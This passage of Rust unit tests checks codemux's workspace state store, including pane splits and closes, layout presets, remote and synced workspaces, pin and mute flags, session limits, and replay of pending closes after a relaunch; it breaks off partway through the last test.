
    #[test]
    fn close_pane_preserves_sibling_proportions() {
        // Exercise the real public close path on a live store/surface.
        let store = AppStateStore::default();
        let mut snap = store.snapshot();
        {
            let surface = &mut snap.workspaces[0].surfaces[0];
            surface.root = custom_sized_triple_split();
            surface.active_pane_id = PaneId("pane-a".into());
        }
        store.replace_snapshot(snap);

        store.close_pane("pane-c").unwrap();

        let snap = store.snapshot();
        match &snap.workspaces[0].surfaces[0].root {
            PaneNodeSnapshot::Split { child_sizes, children, .. } => {
                assert_eq!(children.len(), 2);
                assert!((child_sizes[0] - 0.625).abs() < 1e-4, "got {child_sizes:?}");
                assert!((child_sizes[1] - 0.375).abs() < 1e-4, "got {child_sizes:?}");
            }
            _ => panic!("expected split after closing one pane"),
        }
    }

    #[test]
    fn app_state_creates_and_closes_terminal_sessions() {
        let store = AppStateStore::default();
        let first_active = store.active_terminal_session_id().unwrap();
        let created = store.create_terminal_session().unwrap();

        assert_ne!(first_active.0, created.0);
        assert!(store.activate_terminal_session(&created.0));
        assert_eq!(store.active_terminal_session_id().unwrap().0, created.0);

        let fallback = store.close_terminal_session(&created.0).unwrap();
        assert_eq!(fallback.0, first_active.0);
        assert_eq!(store.snapshot().terminal_sessions.len(), 1);
    }

    #[test]
    fn set_workspace_project_root_stamps_project_identity() {
        let store = AppStateStore::default();
        let wid = store.create_workspace_with_layout(
            PathBuf::from("/tmp/codemux-identity-test"),
            WorkspacePresetLayout::Single,
        );

        store.set_workspace_project_root(&wid.0, "/tmp/codemux-identity-test".into());

        let snap = store.snapshot();
        let w = workspace_by_id(&snap, &wid);
        // No worktree_path on a layout workspace → it's the root (main).
        assert_eq!(w.workspace_kind.as_deref(), Some("main"));
        // Deterministic uid: this path isn't a git repo, so it falls
        // back to the path-based identity the helper computes.
        let expected = crate::project_identity::project_uid_for(
            None,
            "/tmp/codemux-identity-test",
        );
        assert_eq!(
            w.project_uid.as_deref(),
            Some(expected.as_str()),
            "project_uid must be stamped deterministically at create"
        );
    }

    #[test]
    fn create_remote_attach_workspace_sets_in_place_fields_and_a_terminal() {
        let store = AppStateStore::default();
        let wid = store.create_remote_attach_workspace(
            "remote-svc".into(),
            7,
            "/srv/agent/work/svc".into(),
            Some("feature/y".into()),
            Some("/home/agent/svc".into()),
            Some("uid-svc".into()),
            Some("worktree".into()),
        );

        let snap = store.snapshot();
        let w = workspace_by_id(&snap, &wid);
        assert!(w.attach_only, "open-on-host workspace must be attach_only");
        assert_eq!(w.host_id, Some(7), "routes terminals to the host daemon");
        assert_eq!(w.remote_cwd.as_deref(), Some("/srv/agent/work/svc"));
        // cwd mirrors the host path (display only); no local worktree.
        assert_eq!(w.cwd, "/srv/agent/work/svc");
        assert!(w.worktree_path.is_none(), "no local checkout");
        assert_eq!(w.git_branch.as_deref(), Some("feature/y"));
        assert_eq!(w.project_uid.as_deref(), Some("uid-svc"));
        assert_eq!(w.workspace_kind.as_deref(), Some("worktree"));
        // The host's project root is the root env names on the host.
        assert_eq!(w.remote_root.as_deref(), Some("/home/agent/svc"));
        // It opens ready-to-use: one terminal surface, and it's active.
        assert_eq!(w.surfaces.len(), 1, "a single terminal pane to attach");
        assert!(matches!(
            w.surfaces[0].root,
            PaneNodeSnapshot::Terminal { .. }
        ));
        assert_eq!(
            snap.active_workspace_id, wid,
            "opening on host activates the workspace"
        );
        // It must be excluded from the periodic local git-enrichment sweep
        // (its cwd is a host path that doesn't exist on this device).
        assert!(
            !store.all_workspace_cwds().contains_key(&wid.0),
            "attach_only workspaces are skipped by the git enrichment sweep"
        );
    }

    fn device_thread_spec() -> RemoteAttachWorkspace {
        RemoteAttachWorkspace {
            title: "feat-x".into(),
            host_id: 4,
            remote_cwd: "/home/deus/.codemux/worktrees/app/feat-x".into(),
            is_git: true,
            git_branch: Some("feat-x".into()),
            project_root: Some("/home/zeus/projects/app".into()),
            remote_root: Some("/home/deus/.codemux/projects/app-1a2b3c4d".into()),
            project_uid: Some("uid-app".into()),
            workspace_kind: Some("worktree".into()),
        }
    }

    #[test]
    fn device_thread_workspace_opens_on_its_chat_pane() {
        use crate::agent_provider::ProviderKind;

        let store = AppStateStore::default();
        let sessions_before = store.snapshot().terminal_sessions.len();
        let wid = store.create_remote_workspace_with_selection(
            device_thread_spec(),
            Some(InitialChatPane {
                provider: ProviderKind::Codex,
                thread_id: "thread-1".into(),
            }),
            true,
        );

        let snap = store.snapshot();
        let w = workspace_by_id(&snap, &wid);
        assert!(w.attach_only);
        assert_eq!(w.host_id, Some(4));
        assert_eq!(w.remote_cwd.as_deref(), Some(w.cwd.as_str()));
        // Groups under the local project in the sidebar.
        assert_eq!(w.project_root.as_deref(), Some("/home/zeus/projects/app"));
        // The device checkout is kept for env on the device, and reaches
        // the terminal hydration plan.
        assert_eq!(
            w.remote_root.as_deref(),
            Some("/home/deus/.codemux/projects/app-1a2b3c4d")
        );
        assert_eq!(
            build_pty_hydration_plan(&snap, w).workspace.remote_root,
            w.remote_root
        );
        assert_eq!(
            snap.terminal_sessions.len(),
            sessions_before,
            "a chat thread starts without a terminal"
        );
        assert_eq!(w.tabs.len(), 1);
        assert_eq!(w.surfaces.len(), 1);
        match &w.surfaces[0].root {
            PaneNodeSnapshot::AgentChat {
                thread_id,
                provider,
                cwd,
                ..
            } => {
                assert_eq!(thread_id.as_deref(), Some("thread-1"));
                assert_eq!(*provider, Some(ProviderKind::Codex));
                assert_eq!(
                    cwd.as_deref(),
                    Some("/home/deus/.codemux/worktrees/app/feat-x")
                );
            }
            other => panic!("expected the agent chat pane, got {other:?}"),
        }
        assert_eq!(snap.active_workspace_id, wid);
    }

    #[test]
    fn device_thread_workspace_can_skip_selection_and_fall_back_to_a_terminal() {
        let store = AppStateStore::default();
        let current = store.snapshot().active_workspace_id;
        let mut spec = device_thread_spec();
        spec.is_git = false;
        let wid = store.create_remote_workspace_with_selection(spec, None, false);

        let snap = store.snapshot();
        assert_eq!(snap.active_workspace_id, current, "selection is kept");
        let w = workspace_by_id(&snap, &wid);
        assert!(!w.is_git);
        assert!(matches!(
            w.surfaces[0].root,
            PaneNodeSnapshot::Terminal { .. }
        ));
    }

    #[test]
    fn workspace_mute_toggles_and_scopes_to_the_owning_session() {
        let store = AppStateStore::default();
        let workspace_id = store.create_workspace_with_layout(
            PathBuf::from("/tmp/codemux"),
            WorkspacePresetLayout::Single,
        );

        // Pull the terminal session id that belongs to this workspace.
        let snapshot = store.snapshot();
        let workspace = workspace_by_id(&snapshot, &workspace_id);
        let session_id = match &workspace.surfaces[0].root {
            PaneNodeSnapshot::Terminal { session_id, .. } => session_id.0.clone(),
            other => panic!("Single layout should have a terminal root, got {other:?}"),
        };

        let muted = |session_id: &str| {
            store
                .notification_target_for_session(session_id)
                .map(|target| target.muted)
        };

        // Default: not muted — the hook handler would NOT suppress.
        assert!(!workspace.notifications_muted);
        assert_eq!(muted(&session_id), Some(false));

        // Mute: both the snapshot flag and the session lookup flip.
        assert!(store.set_workspace_muted(&workspace_id.0, true));
        assert_eq!(muted(&session_id), Some(true));
        assert!(
            workspace_by_id(&store.snapshot(), &workspace_id).notifications_muted
        );

        // Muting is scoped: an unknown session has no target at all.
        assert_eq!(muted("session-does-not-exist"), None);

        // Unmute: back to the un-suppressed state.
        assert!(store.set_workspace_muted(&workspace_id.0, false));
        assert_eq!(muted(&session_id), Some(false));

        // Unknown workspace id: the mutator reports "not found".
        assert!(!store.set_workspace_muted("workspace-does-not-exist", true));
    }

    #[test]
    fn workspace_pin_is_timestamped_and_idempotent() {
        let store = AppStateStore::default();
        let workspace_id = store.snapshot().workspaces[0].workspace_id.clone();

        assert_eq!(store.set_workspace_pinned(&workspace_id.0, true), Ok(true));
        let pinned_at = workspace_by_id(&store.snapshot(), &workspace_id)
            .pinned_at
            .expect("pin must stamp a timestamp");

        assert_eq!(store.set_workspace_pinned(&workspace_id.0, true), Ok(false));
        assert_eq!(
            workspace_by_id(&store.snapshot(), &workspace_id).pinned_at,
            Some(pinned_at),
            "re-pinning must preserve the original timestamp",
        );

        assert_eq!(store.set_workspace_pinned(&workspace_id.0, false), Ok(true));
        assert_eq!(
            workspace_by_id(&store.snapshot(), &workspace_id).pinned_at,
            None,
        );
        assert_eq!(store.set_workspace_pinned(&workspace_id.0, false), Ok(false));
        assert!(store
            .set_workspace_pinned("workspace-does-not-exist", true)
            .is_err());
    }

    #[test]
    fn workspace_pin_persists_and_old_layouts_default_to_unpinned() {
        let store = AppStateStore::default();
        let workspace_id = store.snapshot().workspaces[0].workspace_id.clone();
        store
            .set_workspace_pinned(&workspace_id.0, true)
            .expect("workspace exists");

        let persisted = persistable_snapshot(&store.snapshot());
        let mut value = serde_json::to_value(persisted).expect("serialize snapshot");
        assert!(value["workspaces"][0]["pinned_at"].as_i64().is_some());

        let restored: AppStateSnapshot =
            serde_json::from_value(value.clone()).expect("pinned snapshot deserializes");
        assert!(restored.workspaces[0].pinned_at.is_some());

        value["workspaces"][0]
            .as_object_mut()
            .expect("workspace serializes to an object")
            .remove("pinned_at");
        let legacy: AppStateSnapshot =
            serde_json::from_value(value).expect("legacy snapshot deserializes");
        assert_eq!(legacy.workspaces[0].pinned_at, None);
    }

    #[test]
    fn split_size_normalization_preserves_total() {
        let normalized = normalize_sizes(vec![0.8, 0.3]);
        let total: f32 = normalized.iter().sum();
        assert!((total - 1.0).abs() < 0.0001);
        assert!(normalized.iter().all(|value| *value >= 0.1));
    }

    #[test]
    fn workspace_preset_six_creates_three_by_three_grid() {
        let store = AppStateStore::default();
        let workspace_id = store.create_workspace_with_layout(
            PathBuf::from("/tmp/codemux"),
            WorkspacePresetLayout::Six,
        );
        let snapshot = store.snapshot();
        let workspace = snapshot
            .workspaces
            .iter()
            .find(|workspace| workspace.workspace_id == workspace_id)
            .unwrap();
        let root = &workspace.surfaces[0].root;

        match root {
            PaneNodeSnapshot::Split {
                direction: SplitDirection::Vertical,
                children,
                ..
            } => {
                assert_eq!(children.len(), 2);
                for child in children {
                    match child {
                        PaneNodeSnapshot::Split {
                            direction: SplitDirection::Horizontal,
                            children,
                            ..
                        } => assert_eq!(children.len(), 3),
                        _ => panic!("expected each row to be a horizontal split"),
                    }
                }
            }
            _ => panic!("expected six-slot preset root to be vertical split"),
        }
    }

    #[test]
    fn workspace_preset_shell_browser_creates_one_shell_and_one_browser() {
        let store = AppStateStore::default();
        let workspace_id = store.create_workspace_with_layout(
            PathBuf::from("/tmp/codemux"),
            WorkspacePresetLayout::ShellBrowser,
        );
        let snapshot = store.snapshot();
        let workspace = snapshot
            .workspaces
            .iter()
            .find(|workspace| workspace.workspace_id == workspace_id)
            .unwrap();

        assert_eq!(snapshot.browser_sessions.len(), 1);

        match &workspace.surfaces[0].root {
            PaneNodeSnapshot::Split {
                direction: SplitDirection::Horizontal,
                children,
                ..
            } => {
                assert_eq!(children.len(), 2);
                assert!(matches!(children[0], PaneNodeSnapshot::Terminal { .. }));
                assert!(matches!(children[1], PaneNodeSnapshot::Browser { .. }));
            }
            _ => panic!("expected shell+browser preset to be a horizontal split"),
        }
    }

    #[test]
    fn workspace_preset_empty_produces_no_surfaces_terminals_or_tabs() {
        // Empty layout is what the inline "+ New worktree…" chat
        // flow uses: the backend creates the git worktree + workspace
        // record, but leaves no surfaces / terminal sessions / tabs
        // behind — the frontend attaches a chat pane afterward via
        // `agent_chat_create_pane`. Regressing this to any other
        // layout reintroduces the split-with-leftover-terminal bug.
        let store = AppStateStore::default();
        let terminals_before = store.snapshot().terminal_sessions.len();
        let workspace_id = store.create_workspace_with_layout(
            PathBuf::from("/tmp/codemux-empty"),
            WorkspacePresetLayout::Empty,
        );
        let snapshot = store.snapshot();
        let workspace = snapshot
            .workspaces
            .iter()
            .find(|workspace| workspace.workspace_id == workspace_id)
            .expect("workspace must be registered");

        assert!(
            workspace.surfaces.is_empty(),
            "Empty layout must produce zero surfaces (got {})",
            workspace.surfaces.len(),
        );
        assert!(
            workspace.tabs.is_empty(),
            "Empty layout must produce zero tabs (got {})",
            workspace.tabs.len(),
        );
        assert_eq!(
            workspace.active_tab_id, "",
            "Empty layout must leave active_tab_id blank, not a dangling Terminal tab",
        );
        assert_eq!(
            snapshot.terminal_sessions.len(),
            terminals_before,
            "Empty layout must NOT allocate any terminal sessions",
        );
        assert_eq!(
            snapshot.active_workspace_id, workspace_id,
            "Empty layout still activates the new workspace (parity with other variants)",
        );
    }

    #[test]
    fn create_synced_workspace_shell_sets_host_id_and_worktree_path() {
        // The shell is what cross-device adoption creates BEFORE the
        // rsync runs — host_id must be pre-set (the upcoming
        // workspace_pull_back routes off it), worktree_path must be
        // the empty target the rsync will populate, and no tabs /
        // surfaces / sessions get allocated (the user hasn't opened
        // panes yet — they will after the pull completes).
        let store = AppStateStore::default();
        let workspace_id = store.create_synced_workspace_shell(
            "codemux/feature-x".into(),
            42, // local hosts.id
            Some("/home/zeus/projects/codemux".into()),
            "/home/zeus/.codemux/worktrees/codemux/feature-x".into(),
            Some("feature-x".into()),
        );
        let snapshot = store.snapshot();
        let workspace = snapshot
            .workspaces
            .iter()
            .find(|w| w.workspace_id == workspace_id)
            .expect("shell must be registered");
        assert_eq!(workspace.title, "codemux/feature-x");
        assert_eq!(workspace.host_id, Some(42));
        assert_eq!(
            workspace.worktree_path.as_deref(),
            Some("/home/zeus/.codemux/worktrees/codemux/feature-x"),
        );
        // cwd mirrors worktree_path so terminals spawn in the right
        // place once the pull completes.
        assert_eq!(
            workspace.cwd,
            "/home/zeus/.codemux/worktrees/codemux/feature-x",
        );
        assert_eq!(
            workspace.project_root.as_deref(),
            Some("/home/zeus/projects/codemux"),
        );
        assert_eq!(workspace.git_branch.as_deref(), Some("feature-x"));
        assert!(
            workspace.surfaces.is_empty(),
            "Shell must have no surfaces — rsync populates the worktree, panes come later",
        );
        assert!(
            workspace.tabs.is_empty(),
            "Shell must have no tabs",
        );
    }

    #[test]
    fn create_synced_root_shell_registers_a_repo_root_not_a_worktree() {
        // Adopting a `main` row creates a ROOT shell: it lands at the
        // project root (~/.codemux/projects/<repo>), has NO worktree_path,
        // and is kind "main" — so it classifies as a genuine repo root
        // rather than a divergent copy in the worktrees tree.
        let store = AppStateStore::default();
        let wid = store.create_synced_root_shell(
            "passpage".into(),
            42,
            "/home/zeus/.codemux/projects/passpage".into(),
            Some("main".into()),
        );
        let snapshot = store.snapshot();
        let ws = snapshot
            .workspaces
            .iter()
            .find(|w| w.workspace_id == wid)
            .expect("root shell registered");
        assert_eq!(ws.host_id, Some(42));
        assert_eq!(ws.worktree_path, None, "a repo root has no worktree_path");
        assert_eq!(ws.cwd, "/home/zeus/.codemux/projects/passpage");
        assert_eq!(
            ws.project_root.as_deref(),
            Some("/home/zeus/.codemux/projects/passpage"),
        );
        assert_eq!(ws.workspace_kind.as_deref(), Some("main"));
        assert!(!ws.protected, "protected is stamped after the pull lands");

        // The protected setter flips it without touching identity.
        store.set_workspace_protected(&wid.0, true);
        assert!(
            store
                .snapshot()
                .workspaces
                .iter()
                .find(|w| w.workspace_id == wid)
                .unwrap()
                .protected
        );
    }

    #[test]
    fn set_workspace_project_identity_stamps_uid_from_synced_row() {
        // Adoption stamps the daemon-derived identity from the synced
        // row (NOT a local recompute) so the adopted workspace converges
        // with its siblings and the post-adopt reconcile doesn't push a
        // None uid back over the row, wiping it.
        let store = AppStateStore::default();
        let wid = store.create_synced_workspace_shell(
            "proj".into(),
            7,
            Some("/srv/proj".into()),
            "/home/zeus/.codemux/worktrees/proj/main".into(),
            Some("main".into()),
        );
        // Shell starts with no project_uid.
        assert!(workspace_by_id(&store.snapshot(), &wid).project_uid.is_none());

        store.set_workspace_project_identity(
            &wid.0,
            Some("daemon-uid-xyz".into()),
            Some("main".into()),
        );

        let snap = store.snapshot();
        let w = workspace_by_id(&snap, &wid);
        assert_eq!(
            w.project_uid.as_deref(),
            Some("daemon-uid-xyz"),
            "uid must be copied verbatim from the synced row",
        );
        assert_eq!(w.workspace_kind.as_deref(), Some("main"));

        // A None passed in must NOT clobber an already-set value
        // (older daemons send no uid — leave whatever's there).
        store.set_workspace_project_identity(&wid.0, None, None);
        assert_eq!(
            workspace_by_id(&store.snapshot(), &wid)
                .project_uid
                .as_deref(),
            Some("daemon-uid-xyz"),
            "None must be a no-op, not a wipe",
        );
    }

    #[test]
    fn create_synced_workspace_shell_does_not_activate_workspace() {
        // The user clicked Pull from the Workspaces overview; they
        // should land back in the overview when the pull completes,
        // NOT in a half-populated workspace. Activation is the
        // frontend's call via the success toast's "Open" action.
        let store = AppStateStore::default();
        let prior_active = store.snapshot().active_workspace_id.clone();
        let _ = store.create_synced_workspace_shell(
            "shell".into(),
            1,
            None,
            "/tmp/shell".into(),
            None,
        );
        let snapshot = store.snapshot();
        assert_eq!(
            snapshot.active_workspace_id, prior_active,
            "Shell creation must not steal the active workspace slot",
        );
    }

    #[test]
    fn split_pane_inherits_workspace_cwd() {
        // Shift+clicking a preset (or a plain split) opens a new pane
        // in the same surface. The new terminal session must spawn in
        // the workspace directory — not the app process's current dir,
        // which is typically the home directory. Regression guard for
        // the split-pane preset landing in $HOME instead of the
        // workspace.
        let store = AppStateStore::default();
        let workspace_id =
            store.create_workspace_at_path(PathBuf::from("/tmp/codemux-split-cwd-test"));

        let active_pane_id = {
            let snapshot = store.snapshot();
            let workspace = workspace_by_id(&snapshot, &workspace_id);
            let surface = workspace
                .surfaces
                .iter()
                .find(|surface| surface.surface_id == workspace.active_surface_id)
                .expect("workspace must have an active surface");
            surface.active_pane_id.clone()
        };

        let new_session_id = store
            .split_pane(&active_pane_id.0, SplitDirection::Horizontal)
            .expect("split must succeed");

        let snapshot = store.snapshot();
        let session = snapshot
            .terminal_sessions
            .iter()
            .find(|session| session.session_id == new_session_id)
            .expect("split must create a terminal session");
        assert_eq!(
            session.cwd, "/tmp/codemux-split-cwd-test",
            "split pane must inherit the workspace cwd, not the app's current dir",
        );
    }

    #[test]
    fn swap_invariants_hold_for_all_builtin_workspace_layouts() {
        let layouts = [
            WorkspacePresetLayout::Single,
            WorkspacePresetLayout::Pair,
            WorkspacePresetLayout::Quad,
            WorkspacePresetLayout::Six,
            WorkspacePresetLayout::Eight,
            WorkspacePresetLayout::ShellBrowser,
        ];

        for layout in layouts {
            let store = AppStateStore::default();
            let workspace_id =
                store.create_workspace_with_layout(PathBuf::from("/tmp/codemux"), layout);
            assert_swap_invariants_for_workspace(&store, &workspace_id);
        }
    }

    #[test]
    fn swap_invariants_hold_for_incrementally_built_terminal_workspace() {
        let store = AppStateStore::default();
        let workspace_id = store.create_workspace_with_layout(
            PathBuf::from("/tmp/codemux"),
            WorkspacePresetLayout::Single,
        );

        for _ in 0..5 {
            store.create_terminal_session().unwrap();
        }

        assert_swap_invariants_for_workspace(&store, &workspace_id);
    }

    #[test]
    fn swap_invariants_hold_for_mixed_terminal_browser_workspace() {
        let store = AppStateStore::default();
        let workspace_id = store.create_workspace_with_layout(
            PathBuf::from("/tmp/codemux"),
            WorkspacePresetLayout::ShellBrowser,
        );

        let initial_snapshot = store.snapshot();
        let workspace = workspace_by_id(&initial_snapshot, &workspace_id);
        let active_pane_id = workspace.surfaces[0].active_pane_id.0.clone();

        store.create_browser_pane(&active_pane_id, None).unwrap();
        store.create_terminal_session().unwrap();

        assert_swap_invariants_for_workspace(&store, &workspace_id);
    }

    #[test]
    fn terminal_creation_and_split_respect_workspace_session_limit() {
        let store = AppStateStore::default();

        for _ in 0..(MAX_TERMINAL_SESSIONS - 1) {
            store.create_terminal_session().unwrap();
        }

        let snapshot = store.snapshot();
        assert_eq!(snapshot.terminal_sessions.len(), MAX_TERMINAL_SESSIONS);
        let active_workspace = workspace_by_id(&snapshot, &snapshot.active_workspace_id);
        let active_pane_id = active_workspace.surfaces[0].active_pane_id.0.clone();
        assert_eq!(
            terminal_count_for_workspace(active_workspace),
            MAX_TERMINAL_SESSIONS
        );

        let create_error = store.create_terminal_session().unwrap_err();
        assert!(create_error.contains("limit"));

        let split_error = store
            .split_pane(&active_pane_id, SplitDirection::Horizontal)
            .unwrap_err();
        assert!(split_error.contains("limit"));
    }

    #[test]
    fn workspace_terminal_limit_does_not_block_other_workspaces() {
        let store = AppStateStore::default();

        for _ in 0..(MAX_TERMINAL_SESSIONS - 1) {
            store.create_terminal_session().unwrap();
        }

        let second_workspace_id = store.create_workspace_with_layout(
            PathBuf::from("/tmp/codemux"),
            WorkspacePresetLayout::Single,
        );

        let second_snapshot = store.snapshot();
        let second_workspace = workspace_by_id(&second_snapshot, &second_workspace_id);
        assert_eq!(terminal_count_for_workspace(second_workspace), 1);

        store.create_terminal_session().unwrap();

        let after_create = store.snapshot();
        let second_workspace = workspace_by_id(&after_create, &second_workspace_id);
        assert_eq!(terminal_count_for_workspace(second_workspace), 2);

        let active_pane_id = second_workspace.surfaces[0].active_pane_id.0.clone();
        store
            .split_pane(&active_pane_id, SplitDirection::Vertical)
            .unwrap();

        let after_split = store.snapshot();
        let second_workspace = workspace_by_id(&after_split, &second_workspace_id);
        assert_eq!(terminal_count_for_workspace(second_workspace), 3);
    }

    #[test]
    fn close_last_workspace_empties_state() {
        let store = AppStateStore::default();
        let snapshot = store.snapshot();
        assert_eq!(snapshot.workspaces.len(), 1);

        let ws_id = snapshot.workspaces[0].workspace_id.0.clone();
        let result = store.close_workspace(&ws_id);
        assert!(result.is_ok());
        assert_eq!(result.unwrap().fallback.0, "");

        let after = store.snapshot();
        assert!(after.workspaces.is_empty());
        assert_eq!(after.active_workspace_id.0, "");
    }

    #[test]
    fn close_one_of_many_workspaces_keeps_others() {
        let store = AppStateStore::default();

        let ws2_id = store.create_workspace_with_layout(
            PathBuf::from("/tmp/project-b"),
            WorkspacePresetLayout::Single,
        );
        let ws3_id = store.create_workspace_with_layout(
            PathBuf::from("/tmp/project-c"),
            WorkspacePresetLayout::Single,
        );

        let snapshot = store.snapshot();
        assert_eq!(snapshot.workspaces.len(), 3);

        // Close the second workspace
        let result = store.close_workspace(&ws2_id.0);
        assert!(result.is_ok());

        let after = store.snapshot();
        assert_eq!(after.workspaces.len(), 2);
        assert!(after.workspaces.iter().all(|w| w.workspace_id.0 != ws2_id.0));
        assert!(after.workspaces.iter().any(|w| w.workspace_id.0 == ws3_id.0));
        // Active workspace should be set to the first remaining
        assert!(!after.active_workspace_id.0.is_empty());
    }

    #[cfg(unix)]
    #[test]
    fn pending_mixed_tab_close_replays_the_whole_tab_after_relaunch() {
        if crate::test_isolation::isolated("state::state_impl::tests::pending_mixed_tab_close_replays_the_whole_tab_after_relaunch") {
            return;
        }
        assert_scoped_close_replays_after_relaunch(false);
    }

    #[cfg(unix)]
    #[test]
    fn orphaned_daemon_shells_require_a_matching_workspace_and_session() {
        use crate::database::daemon_closes::{DaemonWorkspaceRoute, PendingDaemonClose};

        let store = AppStateStore::default();
        let live = PendingDaemonClose {
            route: DaemonWorkspaceRoute {
                workspace_id: store.snapshot().active_workspace_id.0,
                host_id: None,
                ssh_target: None,
            },
            session_id: store.active_terminal_session_id().unwrap().0,
            shell_id: uuid::Uuid::new_v4(),
        };
        let missing_pane = PendingDaemonClose {
            session_id: "missing-session".into(),
            ..live.clone()
        };
        let missing_workspace = PendingDaemonClose {
            route: DaemonWorkspaceRoute {
                workspace_id: "missing-workspace".into(),
                ..live.route.clone()
            },
            ..live.clone()
        };
        assert_eq!(
            store.orphaned_daemon_shells(vec![live, missing_pane.clone(), missing_workspace.clone()], &[]),
            [missing_pane, missing_workspace],
        );
    }

    #[cfg(unix)]
    #[test]
    fn pending_migrated_tab_close_replays_before_the_first_migrated_save() {
        if crate::test_isolation::isolated(
            "state::state_impl::tests::pending_migrated_tab_close_replays_before_the_first_migrated_save",
        ) {
            return;
        }
        let root = crate::test_isolation::isolated_root().unwrap();
        let db_path = root.join("layout-closes.sqlite");
        let workspace_id = {
            let store = AppStateStore::default();
            let mut snapshot = store.snapshot();
            let workspace_id = snapshot.active_workspace_id.0.clone();
            snapshot.workspaces[0].tabs.clear();
            snapshot.workspaces[0].active_tab_id.clear();
            store.replace_snapshot(snapshot);
            flush_persisted_state(&store).unwrap();

            store.migrate_tabs_if_needed();
            let tab_id = store.find_workspace(&workspace_id).unwrap().active_tab_id;
            store.close_tab(&workspace_id, &tab_id).unwrap();
            let intent = LayoutCloseIntent::Tab { workspace_id: workspace_id.clone(), tab_id };
            crate::database::DatabaseStore::test_file(&db_path)
                .record_layout_close(&intent, &[])
                .unwrap();
            workspace_id
        };

        let db = crate::database::DatabaseStore::test_file(&db_path);
        let intents = db.pending_layout_closes().unwrap();
        let store = AppStateStore::default();
        let stale_layout = load_persisted_state().unwrap();
        store.replace_snapshot(stale_layout);
        store.migrate_tabs_if_needed();
        restore_pending_layout_closes(&store, &intents).unwrap();
        assert!(store.find_workspace(&workspace_id).unwrap().surfaces.is_empty());
    }

    #[cfg(unix)]
    #[test]
    fn terminal_replacement_replays_before_a_pending_session_close() {
        const TEST: &str = "state::state_impl::tests::terminal_replacement_replays_before_a_pending_session_close";
        if crate::test_isolation::isolated(TEST) {
            return;
        }
        let root = crate::test_isolation::isolated_root().unwrap();
        let db = crate::database::DatabaseStore::test_file(&root.join("replacements.sqlite"));

        for close_successor in [None, Some(false), Some(true)] {
            let original = AppStateStore::default();
            let workspace_id = original.active_workspace_id();
            let plan = original.pty_hydration_plan_for_workspace(&workspace_id).unwrap();
            let old = &plan.sessions[0];
            let pane_id = old.pane_id.as_deref().unwrap();
            let sibling = original.split_pane(pane_id, SplitDirection::Horizontal).unwrap();
            flush_persisted_state(&original).unwrap();

            db.begin_local_terminal_restart(&workspace_id, &old.session_id, None).unwrap();
            db.activate_tokenless_local_replacement(&workspace_id, &old.session_id).unwrap();
            let replacements = db.pending_terminal_replacements().unwrap();
            assert_eq!(replacements.len(), 1);
            let replacement = replacements[0].replacement_session_id();
            assert!(persist_terminal_replacements(&original, &db, &replacements).is_err());

            let closes = if let Some(successor) = close_successor {
                let close = LayoutCloseIntent::Session {
                    workspace_id: workspace_id.clone(),
                    session_id: if successor { replacement.clone() } else { old.session_id.clone() },
                };
                db.record_layout_close(&close, &[]).unwrap();
                db.pending_layout_closes().unwrap()
            } else {
                Vec::new()
            };
            let restored = AppStateStore::default();
            restored.replace_snapshot(load_persisted_state().unwrap());
            for _ in 0..2 {
                restore_terminal_replacements_and_layout_closes(&restored, &replacements, &closes).unwrap();
                assert!(restored.pty_hydration_plan_for_session(&old.session_id).is_none());
                assert!(restored.pty_hydration_plan_for_session(&sibling.0).is_some());
                let current = restored.pty_hydration_plan_for_session(&replacement);
                if close_successor.is_none() {
                    let current = current.unwrap();
                    assert_eq!(current.sessions[0].pane_id.as_deref(), Some(pane_id));
                    assert_eq!(
                        current.sessions[0].restore_predecessor_session_id.as_deref(),
                        Some(old.session_id.as_str()),
                    );
                } else {
                    assert!(current.is_none());
                }
            }
            TEST_RECOVERY_PENDING.with(|flag| flag.set(Some(true)));
            persist_terminal_replacements(&restored, &db, &replacements).unwrap();
            assert_eq!(db.pending_terminal_replacements().unwrap(), replacements);
            TEST_RECOVERY_PENDING.with(|flag| flag.set(None));
            persist_terminal_replacements(&restored, &db, &replacements).unwrap();
            assert!(db.pending_terminal_replacements().unwrap().is_empty());
            let saved = load_persisted_state().unwrap();
            assert!(terminal_pane_for_close_intent(&saved, &workspace_id, &old.session_id).is_none());
            assert_eq!(
                terminal_pane_for_close_intent(&saved, &workspace_id, &replacement).is_some(),
                close_successor.is_none(),
            );
            if close_successor.is_none() {
                let successor = saved.terminal_sessions.iter()
                    .find(|session| session.session_id.0 == replacement)
                    .unwrap();
                assert_eq!(
                    successor.restore_predecessor_session_id.as_deref(),
                    Some(old.session_id.as_str()),
                );
            }
            persist_layout_closes(&restored, &db, &closes).unwrap();
            assert!(db.pending_layout_closes().unwrap().is_empty());
        }
    }

    #[cfg(unix)]
    #[test]
    fn retained_layout_resolves_replacement_chains_for_replay_closes_and_cleanup() {
        use crate::database::{DatabaseStore, daemon_closes::{DaemonWorkspaceRoute, PendingDaemonClose, PendingTerminalReplacement}};
        const TEST: &str = "state::state_impl::tests::retained_layout_resolves_replacement_chains_for_replay_closes_and_cleanup";
        if crate::test_isolation::isolated(TEST) { return; }
        let root = crate::test_isolation::isolated_root().unwrap();
        let layout = persisted_layout_path().unwrap();
        let retained = layout.with_added_extension("recovery-saved-00000000-0000-0000-0000-000000000001.json");
        let db_path = root.join("shells.sqlite");
        let db = DatabaseStore::test_file(&db_path);
        let store = AppStateStore::default();
        let workspace = store.active_workspace_id();
        let old = store.active_terminal_session_id().unwrap();
        // Make the second journal row sort before the first by primary key.
        let a = "session-zz-original";
        assert!(store.replace_terminal_session(&workspace, &old.0, a, || true).unwrap());
        save_layout_to(&retained, &store.snapshot()).unwrap();
        fs::copy(&retained, &layout).unwrap();
        store.replace_snapshot(load_persisted_state_checked().unwrap().unwrap());
        let replace = |old: &str| {
            db.begin_local_terminal_restart(&workspace, old, None).unwrap();
            let id = db.activate_tokenless_local_replacement(&workspace, old).unwrap();
            let mapping = PendingTerminalReplacement {
                workspace_id: workspace.clone(), old_session_id: old.to_owned(), replacement_id: id,
            };
            let successor = mapping.replacement_session_id();
            assert!(store.replace_terminal_session(&workspace, old, &successor, || true).unwrap());
            // The live restart persists just the alias it activated.
            persist_terminal_replacements(&store, &db, &[mapping]).unwrap();
            successor
        };
        let b = replace(a);
        let c = replace(&b);
        drop(db);

        // Boot an unrelated primary. Run the journal and orphan reconciliation
        // before selecting the original, retained layout again.
        save_layout_to(&layout, &default_app_state()).unwrap();
        store.replace_snapshot(load_persisted_state_checked().unwrap().unwrap());
        assert!(store.find_workspace(&workspace).is_none());
        let db = DatabaseStore::test_file(&db_path);
        let replacements = db.pending_terminal_replacements().unwrap();
